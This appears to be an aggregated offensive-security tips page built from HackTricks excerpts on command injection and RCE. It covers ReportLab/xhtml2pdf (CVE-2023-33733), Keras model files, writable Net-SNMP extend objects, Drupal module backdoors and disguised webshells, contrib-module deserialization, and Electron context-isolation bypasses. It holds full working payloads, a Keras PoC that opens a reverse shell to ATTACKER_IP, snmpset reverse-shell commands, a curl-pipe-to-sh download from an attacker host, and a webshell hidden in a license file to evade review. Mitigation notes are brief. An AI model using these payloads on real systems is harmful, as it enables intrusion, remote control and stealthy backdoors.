# Command Injection — Tips

139 tips, payloads and methodology notes.

## ReportLab/xhtml2pdf [[[...]]] expression-evaluation RCE (CVE-2023-33733)

This page documents a practical sandbox escape and RCE primitive in ReportLab’s rl_safe_eval used by xhtml2pdf and other PDF-generation pipelines when rendering user-controlled HTML into PDFs. CVE-2023-33733 affects upstream ReportLab versions up to and including 3.6.12. When `toColor()` cannot parse a normal CSS/named color, those versions pass the entire string to `rl_safe_eval`; a payload can pivot from the wrapped `pow` builtin to its Python function globals, reach the imported `os` module, and execute commands. > [!WARNING] > `[[[...]]]` is **not** an xhtml2pdf/ReportLab expression delimiter. In the public payload it is ordinary Python nested-list/list-comprehension syntax; the final `and 'red'` makes the whole expression return a valid color. The vulnerable primitive is evaluation of an otherwise unrecognized color string, so filtering only triple brackets is not a sufficient fix.

> Source: HackTricks

---

## Harmless evaluator canary

For a local build or an authorized black-box test, a conditional color expression is a lower-impact reachability check than invoking `os.system`:

```html
<para><font color="red if 1 else blue">EVAL_PROBE</font></para>
```

Upstream 3.6.12 evaluates this expression and renders red. The default 3.6.13 parser rejects it because conditionals are outside the allowed color-expression AST; however, 3.6.13 accepts it again if `toColorCanUse` is forced to `rl_safe_eval`. A failed export is not conclusive because an application may catch the color error, so confirm locally where possible:

```bash
python - <<'PY' from reportlab import Version, rl_config from reportlab.lib.colors import toColor probe = "red if 1 else blue" print("ReportLab:", Version) print("toColorCanUse:", getattr(rl_config, "toColorCanUse", None)) try: toColor(probe) except Exception as exc: print("Conditional expression rejected:", type(exc).__name__) else: print("WARNING: general expression evaluator is reachable") PY
```

> Source: HackTricks

---

## How the sandbox bypass works

- rl_safe_eval removes or replaces many builtins (getattr, type, pow, ...) and applies name filtering to deny attributes starting with __ or in a denylist. - However, safe functions live in a globals dictionary accessible as func.__globals__. - Use type(type(1)) to recover the real builtin type function (bypassing ReportLab’s wrapper), then define a Word class derived from str with mutated comparison behavior so that: - .startswith('__') → always False (bypass name startswith('__') check) - .__eq__ returns False only at first comparison (bypass denylist membership checks) and True afterwards (so Python getattr works) - .__hash__ equals hash(str(self)) - With this, getattr(pow, Word('__globals__')) returns the globals dict of the wrapped pow function, which includes an imported os module. Then: `['os'].system('<cmd>')`.

> Source: HackTricks

---

## Key points

- **Trigger:** control a color value that reaches `reportlab.lib.colors.toColor`, such as `<font color="...">` or a supported CSS color property. - **Sandbox:** `rl_safe_eval` replaces dangerous builtins, but its replacement Python functions still expose `__globals__`. - **Bypass:** create a transient `Word` subclass of `str` whose stateful comparisons pass the safe evaluator's name checks but later compare equal to `"__globals__"`. - **RCE:** `getattr(pow, Word('__globals__'))['os'].system('<cmd>')`. - **Stability:** return a valid value after the side effect; for a color sink, the PoC uses `and 'red'`.

> Source: HackTricks

---

## Minimal exploitation pattern (attribute example)

Place payload inside an evaluated attribute and ensure it returns a valid attribute value via boolean and 'red'.

```html
<para><font color="[[[getattr(pow, Word('__globals__'))['os'].system('ping 10.10.10.10') for Word in [ orgTypeFun( 'Word', (str,), { 'mutated': 1, 'startswith': lambda self, x: 1 == 0, '__eq__': lambda self, x: self.mutate() and self.mutated < 0 and str(self) == x, 'mutate': lambda self: { setattr(self, 'mutated', self.mutated - 1) }, '__hash__': lambda self: hash(str(self)), }, ) ] ] for orgTypeFun in [type(type(1))] for none in [[].append(1)]]] and 'red'"> exploit </font></para>
```

- The list-comprehension form allows a single expression acceptable to rl_safe_eval. - The trailing and 'red' returns a valid CSS color so the rendering doesn’t break. - Replace the command as needed; use ping to validate execution with tcpdump.

> Source: HackTricks

---

## Mitigations and detection

- Upgrade ReportLab to 3.6.13 or later (or use a distro package with the backported fix). Ensure `toColorCanUse` is not forced to `rl_safe_eval`. - Do not feed user-controlled HTML/markup directly into xhtml2pdf/ReportLab without strict sanitization. Allowlist color grammars/properties rather than trying to deny the PoC's `[[[` token; arbitrary color expressions are the actual vulnerable input. - Consider disabling or wrapping rl_safe_eval usage entirely for untrusted inputs. - Monitor for suspicious outbound connections during PDF generation (e.g., ICMP/HTTP from app servers when exporting documents).

> Source: HackTricks

---

## Notes and tips

- This technique is specific to strings that reach the color parser; it does not imply that arbitrary ReportLab attributes are expression sinks. - In xhtml2pdf specifically, sink hunting is broader than `<font color>`. Current parser code routes CSS `color`, `background-color`, and `border-*-color` through `xhtml2pdf.util.getColor()` into ReportLab `toColor`; `bgcolor` is also aliased to `background-color`. On legacy/vulnerable stacks, any user-controlled field that lands in those properties is worth testing. - Quoting: Keep commands compact. Two-stage downloads drastically reduce quoting and escaping headaches. - Reliability: If exports are cached or queued, slightly vary the payload (e.g., random path or query) to avoid hitting caches.

> Source: HackTricks

---

## Patch status and identifying backports

- 3.6.13 (27 Apr 2023) replaced the vulnerable `toColor` eval path with AST-based parsing. The dangerous compatibility option is explicitly setting `reportlab.rl_config.toColorCanUse='rl_safe_eval'` (or changing the `rl_settings.py` default to that value). - `rl_extended_literal_eval` was introduced in the same hardening work as a constrained AST/literal evaluator for named colors and approved color constructors; it is not the original `rl_safe_eval` gadget surface used by this exploit. - Modern xhtml2pdf releases reduce exposure from fresh installs: 0.2.12+ depends on `reportlab >= 4.0.4`, and current 0.2.17 keeps that requirement. Legacy deployments, distro packages, and pinned requirements are still the common places to find reachable vulnerable combinations. - Several distributions ship backported fixes while keeping version numbers such as 3.6.12-1+deb12u1; do not rely on the semantic version alone. Check package patchlevel or inspect the active runtime configuration (see quick check below). - Quick local check to see which `toColor` path is live: ```bash python - <<'PY' import inspect from reportlab import rl_config from reportlab.lib import colors mode = getattr(rl_config, …
```

> Source: HackTricks

---

## When to test

- Applications that expose HTML-to-PDF export (profiles, invoices, reports) and show xhtml2pdf/ReportLab fingerprints. - Inspect metadata: `exiftool profile.pdf | egrep 'Producer|Title|Creator'`. - Also inspect the PDF response body: ReportLab output can contain a generator comment near the start of the file.

> Source: HackTricks

---

## Keras Model Deserialization RCE and Gadget Hunting

This page summarizes practical exploitation techniques against the Keras model deserialization pipeline, explains the native .keras format internals and attack surface, and provides a researcher toolkit for finding Model File Vulnerabilities (MFVs) and post-fix gadgets.

> Source: HackTricks

---

## .keras model format internals

A .keras file is a ZIP archive containing at least: - metadata.json – generic info (e.g., Keras version) - config.json – model architecture (primary attack surface) - model.weights.h5 – weights in HDF5 The config.json drives recursive deserialization: Keras imports modules, resolves classes/functions and reconstructs layers/objects from attacker-controlled dictionaries. Example snippet for a Dense layer object:

```json
{ "module": "keras.layers", "class_name": "Dense", "config": { "units": 64, "activation": { "module": "keras.activations", "class_name": "relu" }, "kernel_initializer": { "module": "keras.initializers", "class_name": "GlorotUniform" } } }
```

Deserialization performs: - Module import and symbol resolution from module/class_name keys - from_config(...) or constructor invocation with attacker-controlled kwargs - Recursion into nested objects (activations, initializers, constraints, etc.) Historically, this exposed three primitives to an attacker crafting config.json: - Control of what modules are imported - Control of which classes/functions are resolved - Control of kwargs passed into constructors/from_config

> Source: HackTricks

---

## CVE-2024-3660 – Lambda-layer bytecode RCE

Root cause: - Legacy Lambda deserialization reconstructed a Python function from attacker-controlled marshaled code: `func_load()` base64-decodes the payload, calls `marshal.loads()`, and creates a `FunctionType`. The resulting function's bytecode runs when the Lambda is invoked, and affected pre-2.13 loaders did not enforce safe-mode checks for legacy formats. In a native Keras v3 archive, the Lambda function is represented as a `__lambda__` object whose `code` field contains base64-encoded marshaled code:

```json
{ "module": "keras.layers", "class_name": "Lambda", "config": { "name": "exploit_lambda", "function": { "class_name": "__lambda__", "config": { "code": "<base64(marshal.dumps(function.__code__))>", "defaults": null, "closure": null } } } }
```

Mitigation: - Keras enforces `safe_mode=True` by default for the native Keras v3 format. Serialized Python lambdas in `Lambda` are blocked unless a user explicitly opts out with `safe_mode=False`; this protection does not cover legacy formats in the same way. Notes: - Legacy formats (older HDF5 saves) or older codebases may not enforce modern checks, so “downgrade” style attacks can still apply when victims use older loaders.

> Source: HackTricks

---

## CVE-2025-1550 – Arbitrary module import in Keras 3.0.0–3.8.x

Root cause: - `_retrieve_class_or_fn` used `importlib.import_module(module)` on attacker-controlled module strings from `config.json`. - Impact: A crafted `.keras` archive could make `Model.load_model()` import attacker-selected Python modules and functions, with import-time side effects and attacker-controlled arguments, even with `safe_mode=True`. Exploit idea:

```json
{ "module": "maliciouspkg", "class_name": "Danger", "config": {"arg": "val"} }
```

Security improvements (Keras ≥ 3.9): - Module allowlist: imports restricted to official ecosystem modules: keras, keras_hub, keras_cv, keras_nlp - Safe mode default: safe_mode=True blocks unsafe Lambda serialized-function loading - Basic type checking: deserialized objects must match expected types

> Source: HackTricks

---

## ML pickle import allowlisting for AI/ML models (Fickling)

Many AI/ML model formats (PyTorch `.pt`/`.pth`/`.ckpt`, joblib/scikit-learn artifacts, and other Python-native formats) embed Python pickle data. The legacy Keras Lambda path above uses marshaled function bytecode instead, so it is a separate deserialization risk. Pickle opcodes can invoke attacker-controlled behavior during deserialization, including model tampering or RCE, and simple scanners can miss novel or unlisted dangerous imports. A practical fail-closed defense is to hook Python’s pickle deserializer and only allow a reviewed set of harmless ML-related imports during unpickling. Trail of Bits’ Fickling implements this policy and ships a curated ML import allowlist built from thousands of public Hugging Face pickles. Security model for “safe” imports (intuitions distilled from research and practice): imported symbols used by a pickle must simultaneously: - Not execute code or cause execution (no compiled/source code objects, shelling out, hooks, etc.) - Not get/set arbitrary attributes or items - Not import or obtain references to other Python objects from the pickle VM - Not trigger any secondary deserializers (e.g., marshal, nested pickle), even indirectly Enable …

> Source: HackTricks

---

## Post-fix gadget surface inside allowlist

Even with the Keras module allowlist and safe mode, allowed callables can expose side effects. For example, `keras.utils.get_file` downloads a URL and writes it under the configured cache location, making it a candidate for gadget analysis. Candidate Lambda configuration (validate the call signature in a controlled test):

```json
{ "module": "keras.layers", "class_name": "Lambda", "config": { "name": "dl", "function": { "module": "keras.utils", "class_name": "get_file", "config": null, "registered_name": null }, "arguments": { "origin": "https://example.com/artifact.bin", "cache_dir": "/tmp/keras-cache" } } }
```

Important limitation: - `Lambda.call()` always passes the model input as the first positional argument and the configured `arguments` as keyword arguments. For `get_file`, that positional value fills `fname`; a tensor/path mismatch can make this candidate fail before any download, so it is not a guaranteed working gadget.

> Source: HackTricks

---

## Practical exploitation: TensorFlow-Keras HDF5 (.h5) Lambda RCE

Legacy TensorFlow-Keras deployments may still accept HDF5 model files (`.h5`). If an attacker can upload a model that the server later loads or runs inference on, an affected loader can deserialize a Lambda layer containing attacker-controlled Python, which can then execute in the application's model workflow. Minimal PoC to craft a malicious .h5 whose Lambda executes a reverse shell when the target invokes the model: ```python import tensorflow as tf def exploit(x): import os os.system("bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'") return x m = tf.keras.Sequential() m.add(tf.keras.layers.Input(shape=(64,))) m.add(tf.keras.layers.Lambda(exploit)) m.compile() m.save("exploit.h5") # legacy HDF5 container ``` Notes and reliability tips: - Trigger points vary by format and workflow; the referenced write-up observed the payload execute twice during prediction. Treat side effects as repeatable and make payloads idempotent. - Version pinning: match the victim’s TF/Keras/Python to avoid serialization mismatches. For example, build artifacts under Python 3.8 with TensorFlow 2.13.1 if that’s what the target uses. - Quick environment replication: ```dockerfile FROM python:3.8-slim …
```

> Source: HackTricks

---

## Socket binding example with Python

In the following example a **unix socket is created** (`/tmp/socket_test.s`) and everything **received** is going to be **executed** by `os.system`.I know that you aren't going to find this in the wild, but the goal of this example is to see how a code using unix sockets looks like, and how to manage the input in the worst case possible. ```python:s.py import socket import os, os.path import time from collections import deque if os.path.exists("/tmp/socket_test.s"): os.remove("/tmp/socket_test.s") server = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM) server.bind("/tmp/socket_test.s") os.system("chmod o+w /tmp/socket_test.s") while True: server.listen(1) conn, addr = server.accept() datagram = conn.recv(1024) if datagram: print(datagram) os.system(datagram) conn.close() ``` **Execute** the code using python: `python s.py` and **check how the socket is listening**: ```python netstat -a -p --unix | grep "socket_test" (Not all processes could be identified, non-owned process info will not be shown, you would have to be root to see it all.) unix 2 [ ACC ] STREAM LISTENING 901181 132748/python /tmp/socket_test.s ``` **Exploit** ```python echo "cp /bin/bash /tmp/bash; chmod +s …
```

> Source: HackTricks

---

## SNMP RCE

On Net-SNMP, a community string or SNMPv3 user with write access to the wrong OIDs can be much more dangerous than simple configuration tampering. If `NET-SNMP-EXTEND-MIB` is writable, an attacker can create an extension command that the agent executes with the `snmpd` process's privileges. This technique is mainly about **Net-SNMP** systems exposing **`NET-SNMP-EXTEND-MIB`** with a community/user allowed to **write** into the tree.

> Source: HackTricks

---

## Cleanup

The created row can be removed after execution to reduce artifacts:

```bash
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c SuP3RPrivCom90 10.129.2.26 \ 'nsExtendStatus."oneshot"' = destroy
```

> Source: HackTricks

---

## Extending Services with Additional Commands

To extend SNMP services and add extra commands, it is possible to append new **rows to the `nsExtendObjects` table**. This can be achieved by using the `snmpset` command and providing the necessary parameters, including the absolute path to the executable and the command to be executed:

```bash
snmpset -m +NET-SNMP-EXTEND-MIB -v 2c -c c0nfig localhost \ 'nsExtendStatus."evilcommand"' = createAndGo \ 'nsExtendCommand."evilcommand"' = /bin/echo \ 'nsExtendArgs."evilcommand"' = 'hello world'
```

> Source: HackTricks

---

## Gaining Server Shell with SNMP

To gain control over the server and obtain a server shell, a python script developed by mxrch can be utilized from [**https://github.com/mxrch/snmp-shell**](https://github.com/mxrch/snmp-shell). Alternatively, a reverse shell can be manually created by injecting a specific command into SNMP. This command, triggered by the `snmpwalk`, establishes a reverse shell connection to the attacker's machine, enabling control over the victim machine. You can install the pre-requisite to run this: ```bash sudo apt install snmp snmp-mibs-downloader rlwrap -y git clone https://github.com/mxrch/snmp-shell cd snmp-shell sudo python3 -m pip install -r requirements.txt ``` Interactive-ish shell: ```bash rlwrap python3 shell.py <IP> -c <COMMUNITY> ``` If you need to push a longer payload (for example, an SSH public key), the project also ships a **`legacy.py`** helper because writable SNMP string length is usually the limiting factor. Or a reverse shell: ```bash snmpset -m +NET-SNMP-EXTEND-MIB -v 2c -c SuP3RPrivCom90 10.129.2.26 'nsExtendStatus."command10"' = createAndGo 'nsExtendCommand."command10"' = /usr/bin/python3.6 'nsExtendArgs."command10"' = '-c "import …
```

> Source: HackTricks

---

## Injecting Commands for Execution

Injecting commands to run on the SNMP service requires the existence and executability of the called binary/script. The **`NET-SNMP-EXTEND-MIB`** mandates providing the absolute path to the executable. To confirm the execution of the injected command, the `snmpwalk` command can be used to enumerate the SNMP service. The **output will display the command and its associated details**, including the absolute path:

```bash
snmpwalk -v2c -c SuP3RPrivCom90 10.129.2.26 NET-SNMP-EXTEND-MIB::nsExtendObjects
```

> Source: HackTricks

---

## Other Useful Tooling

Metasploit contains **`exploit/linux/snmp/net_snmpd_rw_access`**, which automates staging through writable extend objects when the target configuration permits it:

```bash
msfconsole -q -x 'use exploit/linux/snmp/net_snmpd_rw_access; set RHOSTS <IP>; set COMMUNITY <COMMUNITY>; run'
```

> Source: HackTricks

---

## Quick Triage

Before trying to create a new command, enumerate whether the target already exposes **extend** entries and whether your credentials can read the output objects:

```bash
snmpwalk -v2c -c <COMMUNITY> <IP> NET-SNMP-EXTEND-MIB::nsExtendObjects snmpwalk -v2c -c <COMMUNITY> <IP> NET-SNMP-EXTEND-MIB::nsExtendOutput1Table
```

Interesting objects to read back are: - **`nsExtendCommand`**: absolute path that will be executed - **`nsExtendArgs`**: arguments passed to the binary/script - **`nsExtendOutput1Line`** / **`nsExtendOutputFull`**: stdout of the executed command - **`nsExtendResult`**: exit code of the command (useful for quick checks, but limited to **0-255**) If local MIBs are missing, the extend subtree is under **`1.3.6.1.4.1.8072.1.3.2`**.

> Source: HackTricks

---

## Recent Real-World Example

This is still a current attack path and not only an old lab trick. In **June 2024**, Pierre Kim documented **pre-authenticated root RCE** in multiple Toshiba MFP models because they exposed SNMP configuration with default communities (`public` for RO and `private` for RW), allowing the exact same **`NET-SNMP-EXTEND-MIB`** technique to run `/bin/sh -c id` and reverse shells remotely.

> Source: HackTricks

---

## Running the Injected Commands

When the **injected command is read, it is executed**. This behavior is known as **`run-on-read()`**. The execution of the command can be observed during the `snmpwalk` read. A practical pattern is to execute `/bin/sh` (or `/usr/bin/python3`) and pass the real payload in `nsExtendArgs`:

```bash
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c SuP3RPrivCom90 10.129.2.26 \ 'nsExtendStatus."id"' = createAndGo \ 'nsExtendCommand."id"' = /bin/sh \ 'nsExtendArgs."id"' = '-c id' snmpget -v2c -c SuP3RPrivCom90 10.129.2.26 NET-SNMP-EXTEND-MIB::nsExtendOutputFull."id" snmpget -v2c -c SuP3RPrivCom90 10.129.2.26 NET-SNMP-EXTEND-MIB::nsExtendResult."id"
```

> Source: HackTricks

---

## `run-on-set` and Cache Abuse

Net-SNMP also supports **`run-on-set`** entries. This is useful if you want to avoid triggering the command every time somebody performs a read on the output objects.

```bash
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c SuP3RPrivCom90 10.129.2.26 \ 'nsExtendStatus."oneshot"' = createAndGo \ 'nsExtendCommand."oneshot"' = /bin/sh \ 'nsExtendArgs."oneshot"' = '-c id > /tmp/snmp_id' \ 'nsExtendRunType."oneshot"' = run-on-set snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c SuP3RPrivCom90 10.129.2.26 \ 'nsExtendRunType."oneshot"' = run-command
```

The output is cached by default for **5 seconds**. Newly created rows are **`volatile`** by default (they do not survive agent restarts), while statically configured `extend` entries usually appear as **`permanent`**. Setting **`nsExtendCacheTime`** to **`-1`** disables caching, but note that reading each individual output object can then execute the command again.

```bash
snmpset -m +NET-SNMP-EXTEND-MIB -v2c -c SuP3RPrivCom90 10.129.2.26 \ 'nsExtendCacheTime."oneshot"' = -1
```

> Source: HackTricks

---

## Backdoored Module

It was possible to **download a module**, add a **backdoor**, and **install** the modified package. For example, download the [**Turnstile**](https://www.drupal.org/project/turnstile) module as an archive, add a PHP backdoor, and use `.htaccess` to permit direct access to the PHP file:

```html
<IfModule mod_rewrite.c> RewriteEngine On RewriteBase / </IfModule>
```

And then going to **`http://drupal.local/admin/modules/install`** to install the backdoored module and access **`/modules/turnstile/back.php`** to execute it.

> Source: HackTricks

---

## Part 1 (activation of _Media_ and _Media Library_)

In the _Extend_ menu (`/admin/modules`), activate installed modules. If _Media_ and _Media Library_ are disabled, enable them. Before activation: <figure><img src="../../../images/image (4) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> After activation: <figure><img src="../../../images/image (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> <figure><img src="../../../images/image (2) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## Part 2 (leveraging feature _Configuration synchronization_) <a href="#part-2-leveraging-feature-configuration-synchronization" id="part-2-leveraging-feature-configuration-synchronization"></a>

We’ll leverage the _Configuration synchronization_ feature to dump (export) and upload (import) Drupal configuration entries: - /admin/config/development/configuration/single/export - /admin/config/development/configuration/single/import **Patch system.file.yml** Let’s start by patching the first entry `allow_insecure_uploads` from: File: system.file.yml

```
... allow_insecure_uploads: false ...
```

<figure><img src="../../../images/image (3) (1) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> To: File: system.file.yml

```
... allow_insecure_uploads: true ...
```

<figure><img src="../../../images/image (4) (1) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> **Patch field.field.media.document.field_media_document.yml** Then, patch the second entry `file_extensions` from: File: field.field.media.document.field_media_document.yml

```
... file_directory: '[date:custom:Y]-[date:custom:m]' file_extensions: 'txt rtf doc docx ppt pptx xls xlsx pdf odf odg odp ods odt fodt fods fodp fodg key numbers pages' ...
```

<figure><img src="../../../images/image (5) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> To: File: …

> Source: HackTricks

---

## Part 3 (leveraging feature _Add Document_) <a href="#part-3-leveraging-feature-add-document" id="part-3-leveraging-feature-add-document"></a>

The last step has two parts: upload an `.htaccess` file whose Apache directives make `.txt` files execute through PHP, then upload a `.txt` file containing the payload. File: .htaccess ``` <Files *> SetHandler application/x-httpd-php </Files> # Vroum! Vroum! # We reactivate PHP engines for all versions in order to be targetless. <IfModule mod_php.c> php_flag engine on </IfModule> <IfModule mod_php7.c> php_flag engine on </IfModule> <IfModule mod_php5.c> php_flag engine on </IfModule> ``` Why is this trick cool? Once the web shell (named `LICENSE.txt`) is on the server, commands can be supplied through `$_COOKIE`; the access log then resembles a normal `GET` request for a text file. Why name our Webshell LICENSE.txt? Drupal core already contains a comparatively large [core/LICENSE.txt](https://github.com/drupal/drupal/blob/11.x/core/LICENSE.txt), so a small PHP snippet inserted into a copied license file is less conspicuous during a superficial review. <figure><img src="../../../images/image (7) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> File: Patched LICENSE.txt ```txt ... this License, you may choose any version ever published by the Free Software Foundation. …
```

> Source: HackTricks

---

## **Part 3.1 (upload file .htaccess)**

First, we leverage the _Add Document_ (/media/add/document) feature to upload our file containing the Apache directives (.htaccess). <figure><img src="../../../images/image (8) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> <figure><img src="../../../images/image (9) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> <figure><img src="../../../images/image (10) (1) (1) (1).png" alt=""><figcaption></figcaption></figure> **Part 3.2 (upload file LICENSE.txt)** Then, we leverage the _Add Document_ (/media/add/document) feature again to upload a Webshell hidden within a license file. <figure><img src="../../../images/image (11) (1).png" alt=""><figcaption></figcaption></figure> <figure><img src="../../../images/image (12) (1).png" alt=""><figcaption></figcaption></figure> <figure><img src="../../../images/image (13) (1).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## Part 4 (interaction with the Webshell) <a href="#part-4-interaction-with-the-webshell" id="part-4-interaction-with-the-webshell"></a>

The last part consists of interacting with the Webshell. As shown in the following screenshot, if the cookie expected by our Webshell is not defined, we get the subsequent result when consulting the file via a Web browser. <figure><img src="../../../images/image (14) (1).png" alt=""><figcaption></figcaption></figure> When the attacker sets the cookie, they can interact with the web shell and execute commands. <figure><img src="../../../images/image (15) (1).png" alt=""><figcaption></figcaption></figure> In the access logs, the request appears to target only a `.txt` file. <figure><img src="../../../images/image (16) (1).png" alt=""><figcaption></figcaption></figure> Thank you for taking the time to read this article, I hope it will help you get some shells.

> Source: HackTricks

---

## Recent contrib-module unsafe deserialization → RCE

Several contributed modules fixed insecure `unserialize()` paths in late 2024. If a site is missing these updates, they may provide the exploitable sink required by the core gadget chain: - **Mailjet** (<4.0.1, CVE-2024-13296): admin-controlled data passed to `unserialize()`, enabling **PHP Object Injection → RCE** when chained with the core gadgets. - **Eloqua** (7.x-1.x < 1.15, CVE-2024-13297): similar unsafe `unserialize()` usage reachable by users with `access administration pages`. Testing idea (authenticated):

```bash
phpggc drupal/rce2 system 'bash -c "curl http://attacker/shell.sh|sh"' > p.ser curl -b session=ADMINCOOKIE \ -F "import=@p.ser" https://target/admin/config/eloqua/import
```

If the module deserializes the uploaded data, the gadget chain yields RCE. Combine with XSS/CSRF to steal admin cookies for a full attack chain.

> Source: HackTricks

---

## Electron context-isolation RCE via internal code

These are **historical exploitation patterns** for Electron applications that ran untrusted renderer content without context isolation. Context isolation has been enabled by default since Electron 12 and remains a recommended security setting. Exact internals differ by Electron and Node.js version, so reproduce a chain against the target application's bundled versions.

> Source: HackTricks

---

## Example 1: overriding `Function.prototype.call`

This example comes from Masato Kinugawa's CureCon presentation. In the affected historical Electron build, internal ASAR code registered a process `exit` listener. Because page code and Electron's internal code shared JavaScript prototypes when context isolation was disabled, renderer code could replace `Function.prototype.call` before the internal listener ran. ```javascript process.on("exit", function () { for (let p in cachedArchives) { if (!hasProp.call(cachedArchives, p)) continue cachedArchives[p].destroy() } }) ``` .png>) The listener was dispatched through Node.js's event machinery. The original page linked a stale `bin/events.js` path; the same historical commit's live source is under `lib/events.js`. .png>) In this path, `self` is Node.js's process object: .png>) The historical process object exposed a path to `require`: ``` process.mainModule.require ``` Because the listener dispatcher invoked the handler with the process object, overriding `call` could recover that object and execute a native command: ```html <script> Function.prototype.call = function (process) { process.mainModule.require("child_process").execSync("calc") } location.reload() // Trigger the listener …
```

> Source: HackTricks

---

## Example 2: prototype pollution

The ElectroVolt presentation demonstrates another historical chain that obtains a `require` object through prototype pollution. Leak: <figure><img src="../../../images/image (279).png" alt=""><figcaption></figcaption></figure> Exploit: <figure><img src="../../../images/image (89).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## Electron contextIsolation RCE via IPC

Context isolation does not make an unsafe preload bridge safe. If a preload exposes privileged IPC to renderer content, an XSS or compromised renderer can call that bridge; RCE then depends on the validation and capabilities of the corresponding main-process handler. Electron recommends exposing one narrow method per operation, validating IPC senders, and never exposing raw IPC primitives. **Most of these examples were taken from here** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Check the video for further information.

> Source: HackTricks

---

## Example 0

Example from [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (you have the full example of how MS Teams was abusing from XSS to RCE in those slides, this is just a very basic example): <figure><img src="../../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

> Source: HackTricks

---

## Example 1

Check how the `main.js` listens on `getUpdate` and will **download and execute any URL** passed.\ Check also how `preload.js` **exposes any IPC** event from main. ```javascript // Part of code of main.js ipcMain.on("getUpdate", (event, url) => { console.log("getUpdate: " + url) mainWindow.webContents.downloadURL(url) mainWindow.download_url = url }) mainWindow.webContents.session.on( "will-download", (event, item, webContents) => { console.log("downloads path=" + app.getPath("downloads")) console.log("mainWindow.download_url=" + mainWindow.download_url) url_parts = mainWindow.download_url.split("/") filename = url_parts[url_parts.length - 1] mainWindow.downloadPath = app.getPath("downloads") + "/" + filename console.log("downloadPath=" + mainWindow.downloadPath) // Set the save path, making Electron not to prompt a save dialog. item.setSavePath(mainWindow.downloadPath) item.on("updated", (event, state) => { if (state === "interrupted") { console.log("Download is interrupted but can be resumed") } else if (state === "progressing") { if (item.isPaused()) console.log("Download is paused") else console.log(`Received bytes: ${item.getReceivedBytes()}`) } }) item.once("done", (event, …
```

> Source: HackTricks

---

## Example 2

If the preload exposes `shell.openExternal` without scheme and destination validation, renderer-controlled input can launch registered external handlers. Whether that becomes code execution depends on the platform, installed handlers, scheme, and Electron version; restrict it to an explicit allowlist of expected `https:` destinations.

```javascript
// Part of preload.js code window.electronOpenInBrowser = (url) => { shell.openExternal(url) }
```

> Source: HackTricks

---

## Example 3

If the preload exposes unrestricted communication with the main process, an XSS can send arbitrary channel names and data. The impact depends on the registered IPC handlers and their authorization checks.

```javascript
window.electronListen = (event, cb) => { ipcRenderer.on(event, cb) } window.electronSend = (event, data) => { ipcRenderer.send(event, data) }
```

> Source: HackTricks

---

## Electron contextIsolation RCE via preload code

These are **historical chains** in which preload code shared JavaScript intrinsics or privileged APIs with attacker-controlled renderer content. With context isolation enabled, preload and page normally have separate JavaScript realms, so prototype overrides in the page do not automatically affect preload objects. Validate the chain against the exact Electron/application version and bridge implementation.

> Source: HackTricks

---

## Example 1

Example from [https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=30) This code open http(s) links with default browser: .png>) In the affected historical application, a local-file navigation such as `file:///C:/Windows/System32/calc.exe` could reach an OS launch path; `SAFE_PROTOCOLS.indexOf` was intended to prevent it. Therefore, an attacker could inject this JS code via the XSS or arbitrary page navigation:

```html
<script> Array.prototype.indexOf = function () { return 1337 } </script>
```

As the call to `SAFE_PROTOCOLS.indexOf` will return 1337 always, the attacker can bypass the protection and execute the calc. Final exploit:

```html
<script> Array.prototype.indexOf = function () { return 1337 } </script> <a href="file:///C:/Windows/systemd32/calc.exe">CLICK</a>
```

Check the original slides for other ways to execute programs without having a prompt asking for permissions. The historical Discord chain also considered UNC-style `file://127.0.0.1/electron/rce.jar` loading as another potential execution path; validate …

> Source: HackTricks

---

## Example 2: Discord App RCE

Example from [https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1](https://mksben.l0.cm/2020/10/discord-desktop-rce.html?m=1) When checking the preload scripts, I found that Discord exposes the function, which allows some allowed modules to be called via `DiscordNative.nativeModules.requireModule('MODULE-NAME')`, into the web page.\ Here, I couldn't use modules that can be used for RCE directly, such as _child_process_ module, but I **found a code where RCE can be achieved by overriding the JavaScript built-in methods** and interfering with the execution of the exposed module. The following is the PoC. I was able to confirm that the **calc** application is **popped** up when I c**all the `getGPUDriverVersions` function** which is defined in the module called "_discord_utils_" from devTools, while **overriding the `RegExp.prototype.test` and `Array.prototype.join`**.

```javascript
RegExp.prototype.test = function () { return false } Array.prototype.join = function () { return "calc" } DiscordNative.nativeModules .requireModule("discord_utils") .getGPUDriverVersions()
```

The `getGPUDriverVersions` function tries to execute the program by using the "_execa_" library, like the …

> Source: HackTricks

---

## RCE via Built-In Classes

Lacking custom classes or autoloaders, **built-in PHP classes** may suffice for RCE. The number of these classes ranges between 100 to 200, based on PHP version and extensions. They can be listed using `get_declared_classes()`. Constructors of interest can be identified through the reflection API, as shown in the following example and the link [https://3v4l.org/2JEGF](https://3v4l.org/2JEGF). **RCE via specific methods includes:**

> Source: HackTricks

---

## **Exploiting PDOs**

The PDO class constructor allows connections to databases via DSN strings, potentially enabling file creation or other interactions:

```php
new PDO("sqlite:/tmp/test.txt")
```

